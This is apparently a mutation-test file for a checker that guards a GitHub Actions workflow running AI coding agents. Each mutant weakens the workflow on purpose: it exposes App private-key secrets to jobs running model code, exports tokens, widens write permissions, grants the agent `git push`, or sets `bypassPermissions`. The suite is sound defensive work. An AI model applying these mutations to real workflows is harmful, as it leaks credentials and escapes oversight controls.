            step(w, "body", "compose")["env"]["ISSUE_NUMBER"] = "${{ needs.agent.outputs.issue }}"

        def outcome_from_a_file(w):
            step(w, "body", "compose")["env"]["FINISHED"] = "${{ needs.agent.outputs.collect_problem }}"

        def ignorable(w):
            step(w, "body", "compose")["continue-on-error"] = True

        def extra_run(w):
            w["jobs"]["body"]["steps"].insert(1, {"name": "x", "run": "bash .agent/setup.sh"})

        def writes(w):
            w["jobs"]["body"]["permissions"] = {"contents": "write"}

        def for_epics(w):
            w["jobs"]["body"]["if"] = w["jobs"]["body"]["if"].replace(
                " && needs.route.outputs.epic != 'true'", "")

        def implicit_success(w):
            w["jobs"]["body"]["if"] = "needs.route.outputs.epic != 'true'"

        def credentialed(w):
            w["jobs"]["body"]["steps"][0]["with"] = {"ref": "${{ needs.synthesis.outputs.parent }}"}

        def unreported(w):
            del w["jobs"]["body"]["outputs"]

        def the_event_checkout(w):
            del w["jobs"]["body"]["steps"][0]["with"]["ref"]

        def the_implementers_patch(w):
            next(s for s in w["jobs"]["body"]["steps"]
                 if str(s.get("uses", "")).startswith("actions/download-artifact@"))["with"]["name"] = "agent-patch"

        def before_the_synthesis(w):
            w["jobs"]["body"]["if"] = w["jobs"]["body"]["if"].replace(" && needs.synthesis.result == 'success'", "")

        self.cases(((secret, "job `body` references no secret"),
                    (model_number, "job `body` runs the tested script and nothing else, on the event's issue number"),
                    (outcome_from_a_file, "job `body` runs the tested script and nothing else"),
                    (ignorable, "job `body` runs the tested script and nothing else"),
                    (extra_run, "job `body` runs the tested script and nothing else"),
                    (writes, "job `body` holds exactly contents: read"),
                    (for_epics, "job `body` runs after a single-issue implementer succeeded, never for an epic"),
                    (implicit_success, "job `body` runs after a single-issue implementer succeeded"),
                    (credentialed, "job `body` checks out the synthesis' parent uncredentialed"),
                    (the_event_checkout, "job `body` checks out the synthesis' parent uncredentialed"),
                    (the_implementers_patch, "downloads the final candidate"),
                    (before_the_synthesis, "job `body` runs after a single-issue implementer succeeded"),
                    (unreported, "job `body` hands its refusal to report")))


class PublishAppToken(Checker):
    """The App token is the credential of the push and of `gh pr create`, and
    of nothing else; each mutant swaps a piece back or widens it."""

    def test_publish_app_token_weakened_is_rejected(self):
        def pub(w):
            return w["jobs"]["publish"]["steps"]

        def by_id(w, sid):
            return next(s for s in pub(w) if s.get("id") == sid)

        def push_step(w):
            return named(w, "publish", "Push the verified commit to a literal agent ref")

        def push_on_job_token(w):
            env = push_step(w)["env"]
            env["GIT_CONFIG_KEY_0"] = env["GIT_CONFIG_KEY_0"].replace(
                "steps.app-token.outputs.token", "secrets.GITHUB_TOKEN")

        def push_without_auth(w):
            for k in ("GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_CONFIG_VALUE_0"):
                del push_step(w)["env"][k]

        def pr_on_job_token(w):
            by_id(w, "pr")["env"]["GH_TOKEN"] = "${{ secrets.GITHUB_TOKEN }}"

        def persisted(w):
            pub(w)[0]["with"]["persist-credentials"] = True

        def persistence_dropped(w):
            del pub(w)[0]["with"]["persist-credentials"]

        def owner(w):
            by_id(w, "app-token")["with"]["owner"] = "some-org"

        def repositories(w):
            by_id(w, "app-token")["with"]["repositories"] = "this,other"

        def kept_after_the_job(w):
            by_id(w, "app-token")["with"]["skip-token-revoke"] = "true"

        def workflows_too(w):
            by_id(w, "app-token")["with"]["permission-workflows"] = "write"

        def issues_too(w):
            by_id(w, "app-token")["with"]["permission-issues"] = "write"

        def no_pull_requests(w):
            del by_id(w, "app-token")["with"]["permission-pull-requests"]

        def falls_back(w):
            by_id(w, "app-token")["continue-on-error"] = True

        def other_action(w):
            by_id(w, "app-token")["uses"] = "tibdex/github-app-token@" + "0" * 40

        def minted_before_the_guards(w):
            st = by_id(w, "app-token")
            pub(w).remove(st)
            pub(w).insert(1, st)

        def comment_on_app_token(w):
            next(s for s in pub(w) if "gh pr comment" in str(s.get("run", "")))["env"]["GH_TOKEN"] = \
                "${{ steps.app-token.outputs.token }}"

        def push_failure_beside_the_token(w):
            push_step(w)["run"] = push_step(w)["run"].replace("exit 1", 'python3 -I .github/agent-neutralise < x; exit 1', 1)

        def job_token_writes(w):
            w["jobs"]["publish"]["permissions"]["contents"] = "write"

        def secret_in_cap(w):
            by_id(w, "cap")["env"]["X"] = "${{ secrets.AGENT_APP_PRIVATE_KEY }}"

        def deprecated_app_id(w):
            inputs = by_id(w, "app-token")["with"]
            del inputs["client-id"]
            inputs["app-id"] = "${{ secrets.AGENT_APP_ID }}"

        def client_id_from_a_secret(w):
            by_id(w, "app-token")["with"]["client-id"] = "${{ secrets.AGENT_APP_CLIENT_ID }}"

        def no_mint_failure_path(w):
            pub(w).remove(by_id(w, "app-token-failed"))

        def mint_failure_on_any_failure(w):
            by_id(w, "app-token-failed")["if"] = "failure()"

        def mint_failure_says_the_error(w):
            st = by_id(w, "app-token-failed")
            st["run"] = st["run"].replace("could not be minted", "could not be minted: $ERR", 1)

        def mint_failure_unreported(w):
            w["jobs"]["publish"]["outputs"]["problem"] = w["jobs"]["publish"]["outputs"]["problem"].replace(
                " || steps.app-token-failed.outputs.problem", "")

        def neutralised_beside_the_token(w):
            n = by_id(w, "neutralise")
            by_id(w, "pr")["run"] = n["run"] + by_id(w, "pr")["run"]
            pub(w).remove(n)

        def neutraliser_given_the_token(w):
            by_id(w, "neutralise")["env"] = {"GH_TOKEN": "${{ steps.app-token.outputs.token }}"}

        def neutralised_after_the_mint(w):
            n = by_id(w, "neutralise")
            pub(w).remove(n)
            pub(w).insert(pub(w).index(by_id(w, "pr")), n)

        def token_as_output(w):
            w["jobs"]["publish"]["outputs"]["token"] = "${{ steps.app-token.outputs.token }}"

        def second_minter(w):
            w["jobs"]["report"]["steps"].insert(0, copy.deepcopy(by_id(w, "app-token")))

        def no_environment(w):
            del w["jobs"]["publish"]["environment"]

        def other_environment(w):
            w["jobs"]["publish"]["environment"] = "production"

        def base_fetch_without_auth(w):
            for k in ("GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_CONFIG_VALUE_0"):
                del by_id(w, "base")["env"][k]

        self.cases(((push_on_job_token, "the push in `publish` authenticates with the App token"),
                    (push_without_auth, "the push in `publish` authenticates with the App token"),
                    (pr_on_job_token, "`gh pr create` in `publish` runs on the App token"),
                    (persisted, "checks out the default branch with history and persists no credential"),
                    (persistence_dropped, "checks out the default branch with history and persists no credential"),
                    (owner, "mints the App token once, for this repository"),
                    (repositories, "mints the App token once, for this repository"),
                    (kept_after_the_job, "mints the App token once, for this repository"),
                    (workflows_too, "mints the App token once, for this repository"),
                    (issues_too, "mints the App token once, for this repository"),
                    (no_pull_requests, "mints the App token once, for this repository"),
                    (falls_back, "mints the App token once, for this repository"),
                    (other_action, "write job `publish` uses only known actions"),
                    (minted_before_the_guards, "mints the App token after the last guard and before the push"),
                    (comment_on_app_token,
                     "hands the App token to the push and `gh pr create` and to nothing else"),
                    (job_token_writes, "no job's own token writes contents"),
                    (secret_in_cap, "names the App secrets in its token step alone"),
                    (token_as_output, "hands the App token to no other job"),
                    (second_minter, "the App secrets are named in publish's and resync's token steps"),
                    (no_environment, "runs in the default-branch-only `agent-lane` environment"),
                    (other_environment, "runs in the default-branch-only `agent-lane` environment"),
                    (base_fetch_without_auth, "publish takes the synthesis' parent by the exact step"),
                    (push_failure_beside_the_token, "run only the push and `gh pr create`"),
                    (deprecated_app_id, "mints the App token once, for this repository"),
                    (client_id_from_a_secret, "mints the App token once, for this repository"),
                    (no_mint_failure_path, "says why the App token could not be minted"),
                    (mint_failure_on_any_failure, "says why the App token could not be minted"),
                    (mint_failure_says_the_error, "says why the App token could not be minted"),
                    (mint_failure_unreported, "publish's problem output carries"),
                    (neutralised_beside_the_token, "makes the pull request body and the synthesis inert before"),
                    (neutraliser_given_the_token,
                     "hands the App token to the push and `gh pr create` and to nothing else"),
                    (neutralised_after_the_mint, "makes the pull request body and the synthesis inert before")))

    def test_a_mint_failure_reaches_the_issue_as_its_own_problem(self):
        """The mint fails (no client ID, a wrong key, the App not installed):
        its own fixed line is publish's problem, and report says the model ran
        and nothing was published — not the catch-all about a branch."""
        st = step(BASE, "publish", "app-token-failed")
        self.assertEqual(st["if"], "failure() && steps.app-token.outcome == 'failure'")
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "output"
            result = run_bash(st["run"], tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(output)})
            self.assertEqual(result.returncode, 1)
            lines = output.read_text().splitlines()
        self.assertEqual(len(lines), 1, lines)
        self.assertTrue(lines[0].startswith("problem=the lane's GitHub App token could not be minted"), lines)
        problem = lines[0].split("=", 1)[1]
        self.assertNotIn("/", problem.replace("docs/agent-loop.md", ""))
        calls = Report.run_report(self, PUBLISH_PROBLEM=problem)
        self.assertIn("Not implemented: " + problem + ". The model had already run", calls)
        self.assertNotIn("a branch may exist", calls)
        # The allow case: no problem from publish is still the catch-all.
        self.assertIn("a branch may exist", Report.run_report(self))

    def test_a_job_running_model_or_branch_code_naming_an_app_secret_is_rejected(self):
        for job in (("route", "agent", "agent-opencode", "agent-epic") + LOOP_JOBS
                    + ("synthesis", "lots", "body", "verify-ci", "report")):
            with self.subTest(job=job):
                def mutate(w, job=job):
                    w["jobs"][job]["steps"][-1].setdefault("env", {})["X"] = \
                        "${{ secrets.AGENT_APP_PRIVATE_KEY }}"
                self.assert_fails_with(mutated(mutate), "job `%s` references exactly the secrets it may hold" % job)

    def test_another_job_naming_the_environment_is_rejected(self):
        def mutate(w):
            w["jobs"]["report"]["environment"] = "agent-lane"
        self.assert_fails_with(mutated(mutate), "job `report` names no environment")


class VerifyCi(Checker):
    """CI on the lane's pull request: verify-ci watches for gate.yml's
    pull_request run on publish's commit, from a job holding `actions: read`
    alone, and starts nothing."""

    def test_verify_ci_widened_or_weakened_is_rejected(self):
        def observe(w):
            return w["jobs"]["verify-ci"]["steps"][0]

        def actions_write(w):
            w["jobs"]["verify-ci"]["permissions"]["actions"] = "write"

        def contents_read(w):
            w["jobs"]["verify-ci"]["permissions"]["contents"] = "read"

        def on_publish(w):
            w["jobs"]["publish"]["permissions"]["actions"] = "read"

        def with_checkout(w):
            w["jobs"]["verify-ci"]["steps"].insert(0, {"uses": w["jobs"]["publish"]["steps"][0]["uses"]})

        def with_secret(w):
            observe(w)["env"]["X"] = "${{ secrets.AGENT_PAT }}"

        def before_publish(w):
            w["jobs"]["verify-ci"]["needs"] = ["route"]
            w["jobs"]["verify-ci"]["if"] = "${{ !cancelled() && needs.route.outputs.ready == 'true' }}"

        def implicit_success(w):
            # A bare condition keeps the implicit success(),
            # which two always-skipped implementers make false on every run.
            w["jobs"]["verify-ci"]["if"] = "needs.publish.result == 'success'"

        def always(w):
            w["jobs"]["verify-ci"]["if"] = "${{ always() }}"

        def held_accepted(w):
            observe(w)["run"] = observe(w)["run"].replace('if [ "$held" != "0" ]; then', "if false; then", 1)

        def any_event(w):
            observe(w)["run"] = observe(w)["run"].replace(" --event pull_request", "", 1)

        def any_commit(w):
            observe(w)["run"] = observe(w)["run"].replace('select(.headSha == \\"$HEAD_SHA\\" and ', "select(", 1)

        def other_workflow(w):
            observe(w)["run"] = observe(w)["run"].replace("--workflow gate.yml", "--workflow agent-resync.yml", 1)

        def unbounded(w):
            observe(w)["env"]["POLL_ATTEMPTS"] = "1000"

        def branch_from_an_output(w):
            observe(w)["env"]["BRANCH"] = "${{ needs.publish.outputs.branch }}"

        def dispatches(w):
            observe(w)["run"] += 'gh workflow run gate.yml --ref "$BRANCH"\n'

        def no_timeout(w):
            del w["jobs"]["verify-ci"]["timeout-minutes"]

        def a_service(w):
            w["jobs"]["verify-ci"]["services"] = {"x": {"image": "busybox"}}

        def unheard(w):
            del w["jobs"]["report"]["steps"][0]["env"]["CI"]

        def no_commit_handed_over(w):
            del w["jobs"]["publish"]["outputs"]["commit"]

        self.cases(((actions_write, "job `verify-ci` holds exactly actions: read"),
                    (contents_read, "job `verify-ci` holds exactly actions: read"),
                    (on_publish, "no other job holds an `actions` permission"),
                    (with_checkout, "job `verify-ci` runs one step, no checkout and no action"),
                    (with_secret, "job `verify-ci` holds no secret but its own token"),
                    (before_publish, "job `verify-ci` runs after publish succeeded"),
                    (implicit_success, "past the skipped implementers"),
                    (always, "past the skipped implementers"),
                    (held_accepted, "refuses a held run before it counts any as observed"),
                    (any_event, "reads only the pull_request runs of gate.yml on that commit"),
                    (any_commit, "reads only the pull_request runs of gate.yml on that commit"),
                    (other_workflow, "reads only the pull_request runs of gate.yml on that commit"),
                    (unbounded, "job `verify-ci` runs one step, no checkout and no action"),
                    (branch_from_an_output, "job `verify-ci` runs one step, no checkout and no action"),
                    (dispatches, "reads only the pull_request runs of gate.yml on that commit"),
                    (no_timeout, "every job declares a timeout"),
                    (a_service, "starts no service containers"),
                    (unheard, "report reads CI from exactly"),
                    (no_commit_handed_over, "publish hands verify-ci the commit it built and pushed")))

    def test_a_branch_publish_did_not_push_is_rejected(self):
        def mutate(w):
            st = named(w, "publish", "Push the verified commit to a literal agent ref")
            st["run"] = st["run"].replace("refs/heads/agent/issue-", "refs/heads/agent/run-")
        self.assert_fails_with(mutated(mutate), "the branch `verify-ci` watches is the branch publish pushed")

    def test_a_step_conclusion_read_in_an_expression_is_still_rejected(self):
        """verify-ci's jq reads a workflow run's `.conclusion` from shell
        text, which the pin now allows; a step's, read in an expression or a
        bare `if:`, still fails it."""
        def in_env(w):
            collect(w, "agent")["env"]["X"] = "${{ steps.model.conclusion }}"

        def in_if(w):
            collect(w, "agent")["if"] = "steps.model.conclusion == 'success'"

        self.cases(((in_env, "no expression in the lane reads a step's `conclusion`"),
                    (in_if, "no expression in the lane reads a step's `conclusion`")))

    # The observation itself: the step's own run, with `gh` stubbed to run the
    # step's --jq over a fixture, so a filter that counts the wrong runs, or a
    # held run read as started, fails here and not only in YAML.
    VERIFY_FAKE_GH = """#!/usr/bin/env python3
import os, subprocess, sys
args = sys.argv[1:]
with open(os.environ["FAKE_GH_LOG"], "a") as fh:
    fh.write(" ".join(args) + "\\n")
if os.environ.get("FAKE_RUNS_FAIL"):
    sys.exit("fake gh: HTTP 502")
sys.stdout.write(subprocess.run(["jq", "-r", args[args.index("--jq") + 1]], input=os.environ["FAKE_RUNS_JSON"],
                                capture_output=True, text=True, check=True).stdout)
"""

    def run_verify(self, runs, run=None, fail=False):
        st = BASE["jobs"]["verify-ci"]["steps"][0]
        with tempfile.TemporaryDirectory() as tmp:
            bindir = Path(tmp) / "bin"
            bindir.mkdir()
            (bindir / "gh").write_text(self.VERIFY_FAKE_GH)
            (bindir / "gh").chmod(0o755)
            out = Path(tmp) / "out"
            out.write_text("")
            env = {"PATH": "%s:%s" % (bindir, tool_path("jq", "python3")), "GITHUB_OUTPUT": str(out),
                   "FAKE_GH_LOG": str(Path(tmp) / "gh.log"), "FAKE_RUNS_JSON": json.dumps(runs),
                   "BRANCH": "agent/issue-7-70", "HEAD_SHA": "a" * 40, "POLL_ATTEMPTS": "2", "POLL_SECONDS": "0"}
            if fail:
                env["FAKE_RUNS_FAIL"] = "1"
            result = subprocess.run(["bash", "--noprofile", "--norc", "-eo", "pipefail", "-c", run or st["run"]],
                                    cwd=tmp, env=env, capture_output=True, text=True, timeout=HANG_TIMEOUT)
            outputs = dict(ln.split("=", 1) for ln in out.read_text().splitlines() if "=" in ln)
            log = Path(tmp) / "gh.log"
            calls = log.read_text() if log.exists() else ""
        return result, outputs.get("ci"), calls

    def test_verify_ci_observes_refuses_held_and_bounds_its_poll(self):
        sha = "a" * 40
        started = [{"headSha": sha, "event": "pull_request", "status": "in_progress", "conclusion": ""}]
        held = [{"headSha": sha, "event": "pull_request", "status": "completed", "conclusion": "action_required"},
                {"headSha": sha, "event": "pull_request", "status": "in_progress", "conclusion": ""}]
        elsewhere = [{"headSha": "b" * 40, "event": "pull_request", "status": "in_progress", "conclusion": ""},
                     {"headSha": sha, "event": "workflow_dispatch", "status": "in_progress", "conclusion": ""}]
        result, ci, calls = self.run_verify(started)
        self.assertEqual((result.returncode, ci), (0, "observed"), result.stderr)
        self.assertIn("run list --workflow gate.yml --branch agent/issue-7-70 --event pull_request", calls)
        result, ci, _ = self.run_verify(held)
        self.assertEqual((result.returncode, ci), (1, "held"), result.stderr)
        self.assertIn("held for approval", result.stderr)
        # Another commit's run, or a dispatched one, is not this pull request's.
        result, ci, calls = self.run_verify(elsewhere)
        self.assertEqual((result.returncode, ci), (1, "unobserved"), result.stderr)
        self.assertEqual(calls.count("run list"), 2)
        # An unreadable answer is no answer: the poll goes on, then gives up.
        result, ci, calls = self.run_verify(started, fail=True)
        self.assertEqual((result.returncode, ci), (1, "unobserved"), result.stderr)
        self.assertEqual(calls.count("run list"), 2)
        # A commit that is not hex never reaches the filter.
        result, ci, calls = self.run_verify(started, run=BASE["jobs"]["verify-ci"]["steps"][0]["run"].replace(
            "HEAD_SHA", "HEAD_SHA_UNSET"))
        self.assertEqual((result.returncode, ci, calls), (1, "unobserved", ""), result.stderr)
        # The mutant this test exists for: without the refusal, a held run
        # reads as started.
        run = BASE["jobs"]["verify-ci"]["steps"][0]["run"]
        mutant = run.replace('if [ "$held" != "0" ]; then', "if false; then", 1)
        self.assertNotEqual(mutant, run)
        result, ci, _ = self.run_verify(held, run=mutant)
        self.assertEqual((result.returncode, ci), (0, "observed"), result.stderr)


GATE = ROOT / ".github/workflows/gate.yml"


def evaluate_with_gate(edit):
    """The checker, with gate.yml's text edited as Path.read_text returns it."""
    edited = edit(READ_TEXT(GATE))
    raw = yaml.safe_dump(BASE)

    def read_text(path, *args, **kwargs):
        if path == WORKFLOW:
            return raw
        if path == GATE:
            return edited
        return READ_TEXT(path, *args, **kwargs)

    output = io.StringIO()
    with patch.object(Path, "read_text", read_text), \
            patch.object(sys, "argv", [str(SUITE), str(ROOT)]), \
            contextlib.redirect_stdout(output):
        try:
            exec(CHECKER, {"__name__": "__main__"})
        except SystemExit as exc:
            return exc.code, output.getvalue()
    raise AssertionError("checker did not report a verdict")


class Gate(Checker):
    """gate.yml: pull requests and pushes to main, no dispatch, no concurrency
    group, no job widening contents: read, its three jobs alone, and its
    token on the action-pin verifier's step alone."""

    def assert_gate_fails_with(self, edit, expect):
        self.assertNotEqual(edit(READ_TEXT(GATE)), READ_TEXT(GATE))
        status, output = evaluate_with_gate(edit)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any(expect in line for line in failures),
                        "no FAIL line contains %r:\n%s" % (expect, "\n".join(failures)))

    def test_the_gate_as_checked_in_passes(self):
        status, output = evaluate_with_gate(lambda t: t)
        self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))

    def test_gate_dispatchable_or_widened_is_rejected(self):
        status_job = ("  dispatched-status:\n    name: gate (dispatched) verdict\n    runs-on: ubuntu-latest\n"
                      "    timeout-minutes: 5\n    permissions:\n      statuses: write\n    steps:\n"
                      "      - run: echo verdict\n")
        cases = (
            (lambda t: t.replace("  push:\n    branches: [main]\n",
                                 "  push:\n    branches: [main]\n  workflow_dispatch:\n", 1),
             "gate.yml runs on pull requests and on pushes to main, and on nothing else: no dispatch"),
            (lambda t: t.replace("  push:\n    branches: [main]\n", "  push:\n    branches: ['**']\n", 1),
             "gate.yml runs on pull requests and on pushes to main, and on nothing else: no dispatch"),
            (lambda t: t.replace("\njobs:\n", "\nconcurrency:\n  group: gate-${{ github.ref }}\n  cancel-in-progress: false\n\njobs:\n", 1),
             "declares no concurrency group"),
            (lambda t: t.replace("  harness:\n", "  harness:\n    concurrency: gate-${{ github.ref }}\n", 1),
             "declares no concurrency group"),
            (lambda t: t.replace("        with:\n          persist-credentials: false\n", "", 1),
             "every checkout in gate.yml persists no credential"),
            (lambda t: t.replace("persist-credentials: false", "persist-credentials: true", 2),
             "every checkout in gate.yml persists no credential"),
            (lambda t: t.replace("actions/checkout@d23441a48e516b6c34aea4fa41551a30e30af803", "actions/checkout@v7", 1),
             "every action gate.yml uses is pinned to a commit SHA"),
            (lambda t: t.replace("permissions:\n  contents: read\n", "permissions:\n  contents: write\n", 1),
             "gate.yml holds contents: read, and no job widens it"),
            (lambda t: t.replace("  harness:\n    name: make harness\n    runs-on: ubuntu-latest\n",
                                 "  harness:\n    name: make harness\n    runs-on: ubuntu-latest\n"
                                 "    permissions:\n      statuses: write\n", 1),
             "gate.yml holds contents: read, and no job widens it"),
            (lambda t: t.rstrip("\n") + "\n\n" + status_job, "gate.yml holds contents: read, and no job widens it"),
            (lambda t: t.rstrip("\n") + "\n\n" + status_job, "gate.yml is exactly its three jobs"),
            # The token reaches the verifier alone: not the suite step before
            # it, not the job, not a verifier run that tolerates no resolver.
            (lambda t: t.replace("      - run: bash .github/scripts/verify-action-pins.test.sh\n",
                                 "      - run: bash .github/scripts/verify-action-pins.test.sh\n"
                                 "        env:\n          GH_TOKEN: ${{ github.token }}\n", 1),
             "gate.yml hands its token to one step"),
            (lambda t: t.replace("verify-action-pins.sh --require-resolution", "verify-action-pins.sh", 1),
             "gate.yml hands its token to one step"),
            (lambda t: t.replace("    name: action pins\n",
                                 "    name: action pins\n    env:\n      GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n", 1),
             "gate.yml sets no token at workflow or job scope"),
            (lambda t: t.replace("      - run: make harness\n",
                                 "      - run: make harness\n        env:\n          K: ${{ secrets.AGENT_PAT }}\n", 1),
             "gate.yml holds no secret but its own token"),
            (lambda t: t.replace("name: gate\n", "name: Gate\n", 1),
             "the workflow the resync's workflow_run names is gate.yml's own name"),
            # The final gates run what gate.yml runs, command for command: a
            # step gate.yml gains, or one it runs differently, is a step the
            # gate before publish no longer holds the candidate to.
            (lambda t: t.replace("      - run: make harness\n", "      - run: make harness\n      - run: make e2e\n", 1),
             "job `final-verify-gate` runs every command gate.yml runs"),
            (lambda t: t.replace("      - run: make harness\n", "      - run: make harness\n      - run: make e2e\n", 1),
             "job `final-verify-conflict-gate` runs every command gate.yml runs"),
            (lambda t: t.replace("      - run: bash .github/scripts/verify-action-pins.test.sh\n",
                                 "      - run: bash .github/scripts/verify-action-pins.test.sh --strict\n", 1),
             "final-verify-pins runs gate.yml's action-pin commands"),
            (lambda t: t.replace("        run: make all\n", "        run: make all\n        env:\n          CI: 'true'\n", 1),
             "job `final-verify-fallback` runs every command gate.yml runs"),
            (lambda t: t.replace("        run: make all\n", "        run: make all\n        working-directory: src\n", 1),
             "job `final-verify-gate` runs every command gate.yml runs"),
            (lambda t: t.replace("if not_ready=$(make -s gate-ready 2>&1); then", "if true; then", 1),
             "gate.yml asks `make -s gate-ready` before it runs `make all`"),
        )
        for edit, expect in cases:
            with self.subTest(expect=expect):
                self.assert_gate_fails_with(edit, expect)


class FormatterGrant(Checker):
    """The one carved exception to "agent-epic's grant is agent's plus the
    lot tools": a formatter, declared in the suite when it is added."""

    def evaluate_with_program(self, program, workflow):
        fixtures = {WORKFLOW: yaml.safe_dump(workflow)}

        def read_text(path, *args, **kwargs):
            return fixtures[path] if path in fixtures else READ_TEXT(path, *args, **kwargs)

        output = io.StringIO()
        with patch.object(Path, "read_text", read_text), \
                patch.object(sys, "argv", [str(SUITE), str(ROOT)]), \
                contextlib.redirect_stdout(output):
            try:
                exec(compile(program, str(SUITE), "exec"), {"__name__": "__main__"})
            except SystemExit as exc:
                return exc.code, output.getvalue()
        raise AssertionError("checker did not report a verdict")

    def test_a_formatter_on_the_epic_alone_needs_declaring(self):
        def mutate(wf):
            st = epic_step(wf, "model")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                'Bash(git log *)"', 'Bash(git log *),Bash(gofmt:*)"')
        workflow = mutated(mutate)
        self.assert_fails_with(workflow, "exactly agent's grant plus the lot tools")
        declared = PROGRAM.replace("EPIC_FORMATTER_GRANTS = set()", 'EPIC_FORMATTER_GRANTS = {"Bash(gofmt:*)"}', 1)
        self.assertNotEqual(declared, PROGRAM)
        status, output = self.evaluate_with_program(declared, workflow)
        self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))
        # Declared and not granted is a drift too.
        status, output = self.evaluate_with_program(declared, BASE)
        self.assertNotEqual(status, 0)
        self.assertIn("exactly agent's grant plus the lot tools", output)


def epic_step(workflow, step_id):
    return step(workflow, "agent-epic", step_id)


class EpicMode(GitFixtures, Checker):
    """One label on an epic builds its ready lots, all in one checkout; `lots`
    holds each to the paths it owns, and closes a lot exactly when the patch
    touches a path it owns — by ownership alone, never by history."""

    def test_epic_grant_widened_or_unpinned_is_rejected(self):
        def args(old, new):
            def mutate(w):
                st = epic_step(w, "model")
                self.assertIn(old, st["with"]["claude_args"])
                st["with"]["claude_args"] = st["with"]["claude_args"].replace(old, new)
            mutate.__name__ = new[:40]
            return mutate

        def settings(old, new):
            def mutate(w):
                st = epic_step(w, "model")
                self.assertIn(old, st["with"]["settings"])
                st["with"]["settings"] = st["with"]["settings"].replace(old, new)
            mutate.__name__ = "settings " + old[:30]
            return mutate

        self.cases(((args('Bash(git log *)"', 'Bash(git log *),Bash(git push *)"'),
                     "exactly agent's grant plus the lot tools"),
                    (args("Agent(lot-builder),", "Agent,Agent(lot-builder),"),
                     "exactly agent's grant plus the lot tools"),
                    (args('"Agent(model:*),', '"'), "refuses exactly the sub-agent calls"),
                    (args("Agent(oss-reviewer)", "Agent(Explore)"), "refuses exactly the sub-agent calls"),
                    (args('"maxTurns":300', '"maxTurns":3000'), "sub-agent `lot-builder` has exactly its keys"),
                    # Each builder's 300 is pinned exactly: back at 150, or one
                    # past it, is a regression either way.
                    (args('"maxTurns":300}', '"maxTurns":150}'), "sub-agent `lot-builder` has exactly its keys and 300"),
                    (args('"maxTurns":300}', '"maxTurns":301}'), "sub-agent `lot-builder` has exactly its keys and 300"),
                    (args('"model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":300}',
                          '"model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":150}'),
                     "sub-agent `lot-builder-opus` has exactly its keys and 300"),
                    (args('"tools":["Read","Glob","Grep"]', '"tools":["Read","Glob","Grep","Bash"]'),
                     "the lot reviewer is given the file tools"),
                    (args('"maxTurns":300}', '"maxTurns":300,"permissionMode":"bypassPermissions"}'),
                     "sub-agent `lot-builder` has exactly its keys"),
                    (args("--max-turns 400", "--max-turns 4000"), "`--max-turns` in `agent-epic` is 400"),
                    (args("--max-turns 400", "--max-turns 150"), "`--max-turns` in `agent-epic` is 400"),
                    (args('Bash(git log *)"', 'Bash(git log *),Bash(git commit *)"'),
                     "runs git without writing history"),
                    (args('Bash(git log *)"', 'Bash(git log *),Bash(cd worktrees/*)"'),
                     "reaches no worktree"),
                    (args("Write only the paths the brief lists under Owns", "Write what you need"),
                     "the lot builder writes only its Owns"),
                    (args("Another lot of your wave is writing its own paths at the same moment", "You are alone"),
                     "the lot builder writes only its Owns"),
                    (args("work the brief asks for that is missing, ", ""),
                     "looks for work the brief asks for that is missing"),
                    (settings('"CLAUDE_CODE_DISABLE_BACKGROUND_TASKS":"1",', ""),
                     "the read fence and its four variables"),
                    # FORCE puts every sub-agent on one model over its
                    # definition, so it coming back is the regression now,
                    # with or without its model.
                    (settings('"CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH":"1",',
                              '"CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH":"1","CLAUDE_CODE_SUBAGENT_MODEL":'
                              '"claude-opus-5-5","CLAUDE_CODE_SUBAGENT_MODEL_FORCE":"1",'),
                     "no CLAUDE_CODE_SUBAGENT_MODEL variable"),
                    (settings('"CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH":"1",',
                              '"CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH":"1","CLAUDE_CODE_SUBAGENT_MODEL_FORCE":"1",'),
                     "no CLAUDE_CODE_SUBAGENT_MODEL variable"),
                    # Each sub-agent on the other role's model, or on a
                    # literal or alias the pick never probed.
                    (args('"model":"${{ env.AGENT_DEV_MODEL }}","maxTurns":300',
                          '"model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":300'),
                     "sub-agent `lot-builder` runs its role's model"),
                    (args('"model":"${{ env.AGENT_DEV_MODEL }}","maxTurns":300', '"model":"sonnet","maxTurns":300'),
                     "sub-agent `lot-builder` runs its role's model"),
                    (args('"model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":150,"tools"',
                          '"model":"${{ env.AGENT_DEV_MODEL }}","maxTurns":150,"tools"'),
                     "sub-agent `lot-reviewer` runs its role's model"),
                    (args('"model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":150,"tools"',
                          '"model":"claude-opus-5-5","maxTurns":150,"tools"'),
                     "sub-agent `lot-reviewer` runs its role's model")))

    def test_single_issue_grant_is_not_widened_by_epic_mode(self):
        def mutate(wf):
            st = claude_step(wf, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                '"Read,Glob,Grep"', '"Read,Glob,Grep,Agent(lot-builder),Bash(git commit *)"')
        self.assert_fails_with(mutated(mutate), "is not on the exact list")

    def test_epic_pre_model_mutants_are_rejected(self):
        def a_worktree_step(wf):
            js = job_steps(wf, "agent-epic")
            js.insert(js.index(epic_step(wf, "model")), {
                "id": "worktrees", "name": "Give every lot its own worktree",
                "env": {"LOTS": "${{ needs.route.outputs.lots }}"},
                "run": 'for n in $LOTS; do git worktree add -q -b "lot/$n" "worktrees/lot-$n" HEAD; done\n'})

        def a_git_identity(wf):
            st = epic_step(wf, "snapshot")
            st["run"] += "git config user.name 'github-actions[bot]'\n"

        def a_review_directory(wf):
            st = epic_step(wf, "snapshot")
            st["run"] = st["run"].replace("mkdir -p .agent\n", "mkdir -p .agent/review\n")

